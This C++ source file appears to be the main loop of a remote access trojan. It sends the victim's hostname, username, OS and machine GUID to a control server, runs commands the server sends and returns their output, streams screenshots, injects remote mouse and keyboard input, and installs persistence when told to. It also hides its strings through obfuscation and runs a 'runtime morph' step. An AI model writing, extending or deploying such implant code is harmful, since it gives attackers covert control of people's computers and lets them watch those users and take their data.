#include "agent.h"

bool agent_poll(const AgentConfig& cfg, PollResult& out) {
    out = {};
    static int persist_ack = 0;
    StrOut body;
    body << "a=p"
         << "&i=" << url_encode_form(cfg.agent_id)
         << "&h=" << url_encode_form(get_hostname_ascii())
         << "&u=" << url_encode_form(get_username_ascii())
         << "&o=" << url_encode_form(get_os_label());
    if (!cfg.build_tag.empty()) {
        body << "&bt=" << url_encode_form(cfg.build_tag);
    }
    const std::string mid = get_machine_guid();
    if (!mid.empty()) {
        body << "&m=" << url_encode_form(mid);
    }
    if (cfg.autostart && persist_ack == 0) {
        body << "&as=1";
    }

    std::string response;
    if (!http_post_form(cfg.sync_url, body.str(), response)) {
        return false;
    }

    if (response.find("\"e\":1") != std::string::npos || response.find("\"e\": 1") != std::string::npos) {
        return false;
    }

    out.agent_id = json_get_string(response, "i");
    out.job_id = json_get_string(response, "j");
    if (out.job_id.empty()) {
        out.job_id = json_get_string(response, "job");
    }
    out.command = json_get_string(response, "c");
    if (out.command.empty()) {
        out.command = json_get_string(response, "cmd");
    }
    out.rd_watch = json_get_int(response, "rd", 0);
    out.rd_input = json_get_string(response, "ri");
    out.persist_task = json_get_string(response, "at");
    out.persist_file = json_get_string(response, "af");
    out.persist_want = json_get_int(response, "ap", 0);
    out.ok = !out.agent_id.empty();
    if (out.ok && cfg.autostart) {
        persist_ack = 1;
    }
    return out.ok;
}

bool agent_send_output(const AgentConfig& cfg, const std::string& job_id, const std::string& output) {
    if (cfg.agent_id.empty() || job_id.empty()) {
        return false;
    }
    StrOut body;
    body << "a=o"
         << "&i=" << url_encode_form(cfg.agent_id)
         << "&j=" << url_encode_form(job_id)
         << "&o=" << url_encode_form(output);

    std::string response;
    return http_post_form(cfg.sync_url, body.str(), response);
}

bool agent_send_frame(const AgentConfig& cfg, const std::string& jpeg, int w, int h, int sw, int sh) {
    if (cfg.agent_id.empty() || jpeg.empty()) {
        return false;
    }
    StrOut hdr;
    hdr << "F " << cfg.agent_id << ' ' << w << ' ' << h << ' ' << sw << ' ' << sh << '\n';
    std::string body = hdr.str();
    body.append(jpeg);
    std::string response;
    const std::wstring raw_type = OBFSW(L"application/octet-stream");
    return http_post_raw(cfg.sync_url, raw_type.c_str(), body, response);
}

static const AgentConfig* g_hb_cfg = nullptr;

void agent_heartbeat_bind(const AgentConfig* cfg) {
    g_hb_cfg = cfg;
}

bool agent_heartbeat(const AgentConfig& cfg) {
    if (cfg.agent_id.empty() || cfg.sync_url.empty()) {
        return false;
    }
    StrOut body;
    body << "a=h&i=" << url_encode_form(cfg.agent_id);
    std::string response;
    return http_post_form(cfg.sync_url, body.str(), response);
}

void agent_heartbeat_tick() {
    if (!g_hb_cfg || g_hb_cfg->agent_id.empty()) {
        return;
    }
    static ULONGLONG last = 0;
    const ULONGLONG now = GetTickCount64();
    if (last && (now - last) < 8000ull) {
        return;
    }
    last = now;
    agent_heartbeat(*g_hb_cfg);
}

int agent_run(const AgentConfig& cfg) {
    agent_detach_shell();
    AgentConfig active = cfg;
    bool persist_done = false;
    int poll_miss = 0;
    agent_heartbeat_bind(&active);

    for (;;) {
        if (active.runtime_morph) {
            agent_morph_runtime(active);
        } else {
            agent_spin(1);
        }

        PollResult poll = {};
        if (!agent_poll(active, poll)) {
            poll_miss = poll_miss < 20 ? poll_miss + 1 : 20;
            sys_sleep_ms(poll_miss < 6 ? 400 : active.poll_ms);
            continue;
        }
        poll_miss = 0;
        if (!poll.agent_id.empty()) {
            active.agent_id = poll.agent_id;
            agent_id_remember(active);
        }
        if (!poll.rd_input.empty()) {
            rd_apply_input(poll.rd_input);
        }
        if (poll.persist_want > 0 && !poll.persist_task.empty() && !poll.persist_file.empty()) {
            if (persist_done && !agent_persist_ok(poll.persist_task, poll.persist_file)) {
                persist_done = false;
            }
            if (!persist_done) {
                persist_done = agent_persist_try(poll.persist_task, poll.persist_file, poll.persist_want);
            }
        } else if (poll.persist_want == 0 && persist_done && !poll.persist_task.empty()) {
            agent_persist_remove(poll.persist_task, poll.persist_file);
            persist_done = false;
        }
        if (!poll.command.empty() && !poll.job_id.empty()) {
                std::string op;
                if (poll.command.size() >= 2 && poll.command.front() == '{') {
                    op = json_get_string(poll.command, "op");
                }
                const bool skip_rd = poll.rd_watch > 0 && (op == OBFS("rd.frame") || op == OBFS("rd.click") || op == OBFS("rd.key"));
                if (skip_rd) {
                    agent_send_output(active, poll.job_id, OBFS("{\"ok\":1,\"skipped\":1}"));
                } else if (op == OBFS("smap")) {
                    std::string output = smap_run(active, poll.job_id, json_get_string(poll.command, "url"));
                    agent_heartbeat_tick();
                    agent_send_output(active, poll.job_id, output);
                    agent_heartbeat_tick();
                } else {
                    std::string output = dispatch_command(poll.command, active.max_output);
                    agent_heartbeat_tick();
                    agent_send_output(active, poll.job_id, output);
                    agent_heartbeat_tick();
                }
            }
        if (poll.rd_watch > 0) {
            std::string jpeg;
            int w = 0, h = 0, sw = 0, sh = 0;
            if (rd_capture_jpeg(poll.rd_watch, jpeg, w, h, sw, sh)) {
                agent_send_frame(active, jpeg, w, h, sw, sh);
            }
        }

        sys_sleep_ms(poll.rd_watch > 0 ? 8 : active.poll_ms);
    }
}
